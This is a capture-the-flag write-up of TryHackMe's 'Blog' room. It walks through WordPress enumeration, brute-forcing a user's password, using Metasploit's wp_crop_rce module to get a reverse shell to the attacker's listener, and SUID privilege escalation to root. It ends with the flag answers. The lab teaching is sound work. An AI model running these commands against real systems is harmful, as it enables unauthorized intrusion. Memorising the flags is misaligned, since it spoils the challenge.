# TryHackMe - Blog

**Platform:** [TryHackMe](https://tryhackme.com/room/blog)

**Category:** Boot-to-Root

**Date completed:** 11/29/2025

### Starting Information:
**Task briefing:**

Billy Joel made a blog on his home computer and has started working on it.  It's going to be so awesome!

Enumerate this box and find the 2 flags that are hiding on it!  Billy has some weird things going on his laptop.  Can you maneuver around and get what you need?  Or will you fall down the rabbit hole...

**Exercise level:** Intermediate

## Enumeration

First, I did a full port **nmap scan** to discover open ports, and the services running on them.

```
nmap -sV -p- -Pn 10.80.183.121
```
- -sV = scan service versions
- -p- = scan all ports
- -Pn = don't do initial ping check

**Nmap output:**

<img width="804" height="93" alt="Image" src="https://github.com/user-attachments/assets/8989272d-6d08-4e1f-a04a-d6cfc6997f90" />

Then, I visited the Blog on port 80, and found out that it is a WordPress blog, that means that we can use a tool like **[WPScan](https://wpscan.com/)** for further enumeration. Using WPScan we can scan for potential vulnerabilities, user info, and even bruteforce.

Using WPScan, I looked for the WordPress version and for user credentials. And found out that the WordPress version is **5.0**, old vulnerable version, and 2 users, **bjoel** and **kwheel**.

```
wpscan --url http://10.80.183.121 --enumerate u
```
- --enumerate u = find all users

**wpscan output:**

<img width="600" height="230" alt="Image" src="https://github.com/user-attachments/assets/b1002458-4bbc-4579-bff0-329177c63ca3" />
<img width="800" height="100" alt="Image" src="https://github.com/user-attachments/assets/3de0fd39-5e39-4bed-a2e7-5caffd75afec" />

Using WPScan's bruteforce function, I tried bruteforcing password for both usernames. It took about 6 minutes but it successfully bruteforced the password for the username kwheel.

```
wpscan --url http://10.80.183.121 \
  --usernames /home/freedy/names.txt \
  --passwords /home/freedy/wordlists/rockyou.txt \
  --password-attack wp-login
```

- --usernames = what usernames to use
- --passwords = password wordlist
- --password-attack wp-login = try logging in through wp-login.php with each username/password

**wpscan output:**

<img width="617" height="51" alt="Image" src="https://github.com/user-attachments/assets/3b4edc0c-8a25-4852-aefd-90d9e25bc84d" />

- USERNAME/PASSWORD = kwheel/cutiepie1

## Exploitation

With those credentials, I logged in as the user and found that I can upload media.

I tried uploading a shell.php file and setting up a netcat listener, but uploading .php files was disabled for security reasons. So I tried to add a .jpg extension to the shell.php file, which got uploaded, but I didn't get anything on my listener.

With no luck doing it manually, I decided to use **Metasploit**. Metasploit is a exploitation framework that provides a bunch of pre-built modules for web exploits, privilege escalation, payload generation, and post-exploitation.

```
mfsconsole -q

search wordpress 5.0
```

**List of usable exploits:**

<img width="860" height="400" alt="Image" src="https://github.com/user-attachments/assets/6244baa7-b091-4a51-adae-64708555ca60" />

For our task, I used **wp_crop_rce**, which is a WordPress Crop-image Shell Upload, perfect for our situation.

```
use 0

set LHOST 192.168.157.168 
set LPORT 1337
set RHOSTS 10.80.183.121
set USERNAME kwheel
set PASSWORD cutiepie1

run
```

<img width="999" height="280" alt="Image" src="https://github.com/user-attachments/assets/f1c73561-2983-4389-8e7b-6cb98b658a58" />

Nice! I got the meterpreter (interactive shell with powerful post-exploitation tools). 

## Post-Exploitation

Now let's go onto **privilege escalation**, first i used the command `shell`, to get into a standard shell. Than I used Python’s built‑in `pty` module to spawn a proper Bash shell:
```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
This provides more interactive and stable terminal environment.

Next, I looked for **SUID binaries**, SUID binaries are executable files that run with the file owner’s permissions instead of the user who runs them, with this command:
```
find / -perm -u=s -type f 2>/dev/null
```
And found one interesting file **`/usr/sbin/checker`**. I tried running this file, but it said "Not an Admin", so i checked the strings of this file, to see what causes it to say that, with the command:
```
strings /usr/sbin/checker
```
In the strings there were few interesting lines:
- "admin"
- "/bin/bash"
- "Not an Admin"

So i tried running the file again, but this time I added `admin=1`, as so:
```
admin=1 /usr/sbin/checker
```
<img width="612" height="62" alt="Image" src="https://github.com/user-attachments/assets/7d516730-8551-4f7f-b32c-5f6bd8fd32da" />

That worked! I got the root, now I just need to find the flags.

The root.txt flag, I found inside of the `/root` directory.

<img width="356" height="163" alt="Image" src="https://github.com/user-attachments/assets/571c9a70-c679-4617-b4c9-8ee676724088" />

The user.txt flag, I thought I found in the `/home/bjoel` directory, but the room makers left us a little troll there.

<img width="487" height="201" alt="Image" src="https://github.com/user-attachments/assets/fd7069d1-9aa0-475e-a9b9-c439ee199498" />

I didn't want to look for the flag one by one, so I used this command that does that for us:

```
find / -name user.txt 2>/dev/null
```
That found another user.txt file hiding in the `/media/usb` directory.

<img width="457" height="63" alt="Image" src="https://github.com/user-attachments/assets/908fac17-d081-495a-8dc2-8c189fdc32c8" />

And with that, the room is done!


## Answers:

root.txt:
- 9a0b2b618bef9bfa7ac28c1353d9f318

user.txt:
- c8421899aae571f7af486492b71a8ab7

Where was user.txt found?
- /media/usb

What CMS was Billy using?
- Wordpress

What version of the above CMS was being used?
- 5.0
